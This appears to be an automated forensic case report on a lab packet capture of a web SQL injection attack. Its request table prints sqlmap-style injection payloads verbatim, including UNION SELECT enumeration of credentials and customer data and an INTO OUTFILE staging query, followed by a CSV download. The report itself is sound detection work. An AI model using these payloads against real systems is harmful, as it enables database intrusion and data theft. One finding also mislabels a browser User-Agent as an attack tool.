# CASE02 — Web SQL injection & CSV exfiltration (case02_web_sqli)

**Mode:** Case Library report (committed project evidence)  
**Evidence:** `case02.pcap` SHA-256 `e7980e5a135355fe2535a7df9bebb7dfbf73805edafd51a011a3e0fa3d5823c9`  
**Generated:** 2026-12-18T15:20:29Z

## CASE02 — Web SQL injection & CSV exfiltration

**Verdict:** Detected (score 100/100)  
**Rules fired:** WEB-001, WEB-002, WEB-003, WEB-004, WEB-005 of WEB-001, WEB-002, WEB-003, WEB-004, WEB-005  
**ATT&CK:** T1190, T1074.001, T1048.003

Indicators:

- 17 HTTP requests, 10 with SQL-injection syntax, 1 INTO OUTFILE, 1 file downloads, 11 scanner UA

17 HTTP requests — 10 SQL injection, 1 INTO OUTFILE, 1 file download(s) after injection, 11 with a scanner User-Agent, 1 cleartext credential form(s).

| Time (UTC) | Client | Method | URI | Status | Flags |
|---|---|---|---|---|---|
| 2026-11-03 13:20:04.205Z | 192.168.56.10 | POST | `/login.php` | 302 | creds |
| 2026-11-03 13:21:35.455Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1'&Submit=Submit` | 200 | scanner |
| 2026-11-03 13:21:36.085Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:36.655Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 1-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:37.379Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 2-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:38.240Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 3-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:38.726Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT 1,2-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:39.342Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT user(),database()-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:40.199Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT table_name,table_schema FROM information_schema.tables WHERE table_schema='dvwa'-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:40.611Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='customers'-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:41.321Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:42.067Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,email,phone,card_last4) FROM customers INTO OUTFILE '/var/ww` | 200 | sqli, outfile, scanner |
| 2026-11-03 13:22:12.874Z | 192.168.56.10 | GET | `/dump/customers.csv` | 200 | exfil |

| User-Agent | Requests |
|---|---:|
| `sqlmap/1.7.11#stable (https://sqlmap.org)` | 11 |
| `Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0` | 5 |
| `curl/8.5.0` | 1 |

*Limits:* server-side effects (file actually written, rows returned) are inferred from responses, not from host evidence.

## Alerts

| # | Severity | Rule | Title | Source → Target | ATT&CK | Hits | First seen (UTC) |
|---|---|---|---|---|---|---:|---|
| 4 | **CRITICAL** | WEB-003 | Data staging via SQL INTO OUTFILE | 192.168.56.10 → 192.168.56.30:80 | T1074.001 | 1 | 2026-11-03 13:21:42.067Z |
| 5 | **CRITICAL** | WEB-004 | Data exfiltration after SQL injection | 192.168.56.10 → 192.168.56.30:80 | T1048.003 | 1 | 2026-11-03 13:22:12.887Z |
| 3 | **HIGH** | WEB-001 | SQL injection attempt | 192.168.56.10 → 192.168.56.30:80 | T1190 | 10 | 2026-11-03 13:21:36.085Z |
| 1 | **MEDIUM** | WEB-005 | Cleartext credentials over HTTP | 192.168.56.10 → 192.168.56.30:80 | T1078, T1040 | 1 | 2026-11-03 13:20:04.205Z |
| 2 | **MEDIUM** | WEB-002 | Attack tool user agent | 192.168.56.10 → 192.168.56.30:80 | T1595.002 | 11 | 2026-11-03 13:21:35.455Z |

## Findings

| ID | Finding | ATT&CK | Rating | Evidence | Justification |
|---|---|---|---|---|---|
| OBS-01 | 203 packets in 3 reconstructed flows over 132.9 s | n/a | **Certain** | tshark field export of the sealed pcap; flows.csv | Counted directly from the capture; the pcap hash is recorded in the custody log. |
| OBS-02 | 10 of 17 HTTP requests contain SQL-injection syntax | T1190 | **Certain** | HTTP request URIs (http_requests.csv); alert WEB-001 | Injection strings are visible in cleartext request lines. |
| OBS-03 | 11 requests carry an offensive-tool User-Agent (sqlmap/1.7.11#stable (https://sqlmap.org), Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0) | T1595.002 | **Certain** | HTTP User-Agent header; alert WEB-002 | Header value is directly observed. |
| OBS-04 | 1 request(s) use SQL INTO OUTFILE | T1074.001 | **Certain** | Request URI; alert WEB-003 | The staging statement is directly visible. |
| OBS-05 | 1 file download(s) answered 2xx after injection | T1048.003 | **Certain** | HTTP response code/content-type; alert WEB-004 | Request and successful response are both in the capture. |
| INT-06 | Database contents were staged to a file and exfiltrated over HTTP | T1074.001, T1048.003 | **Likely** | Sequence OUTFILE → download in timeline.csv | Strong sequence, but server-side file contents/origin are not proven by traffic alone. |
| OBS-07 | 1 form submission(s) send password fields in cleartext | T1078, T1040 | **Certain** | urlencoded form keys; alert WEB-005 | Form keys are visible. |

## Alert timeline (UTC)

| Time | Event |
|---|---|
| 2026-11-03 13:20:04.205Z | ALERT WEB-005 Cleartext credentials over HTTP (medium) |
| 2026-11-03 13:21:35.455Z | ALERT WEB-002 Attack tool user agent (medium) |
| 2026-11-03 13:21:36.085Z | ALERT WEB-001 SQL injection attempt (high) |
| 2026-11-03 13:21:42.067Z | ALERT WEB-003 Data staging via SQL INTO OUTFILE (critical) |
| 2026-11-03 13:22:12.887Z | ALERT WEB-004 Data exfiltration after SQL injection (critical) |
